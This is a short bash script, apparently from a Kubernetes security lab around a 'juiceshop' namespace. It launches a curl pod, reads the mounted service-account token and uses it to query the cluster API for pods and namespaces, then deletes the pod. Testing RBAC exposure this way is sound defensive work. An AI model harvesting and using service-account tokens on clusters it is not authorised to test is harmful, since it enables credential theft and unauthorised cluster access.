#!/bin/bash
echo "=== Attack 1: Testing Kubernetes API Access from Pod ==="
echo ""
echo "Creating test pod with curl..."
kubectl run attack-pod --image=curlimages/curl:latest --restart=Never -n juiceshop -- sleep 3600

echo "Waiting for pod to be ready..."
kubectl wait --for=condition=Ready pod/attack-pod -n juiceshop --timeout=60s

echo ""
echo "--- Testing API access from inside the pod ---"
kubectl exec -n juiceshop attack-pod -- sh -c '
echo "Service Account Token:"
cat /var/run/secrets/kubernetes.io/serviceaccount/token | cut -c1-50
echo "..."
echo ""
echo "Trying to list pods in juiceshop namespace:"
TOKEN=$(cat /var/run/secrets/kubernetes.io/serviceaccount/token)
curl -k -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces/juiceshop/pods
echo ""
echo "Trying to list all namespaces:"
curl -k -H "Authorization: Bearer $TOKEN" https://kubernetes.default.svc/api/v1/namespaces
'

echo ""
echo "Cleanup..."
kubectl delete pod attack-pod -n juiceshop
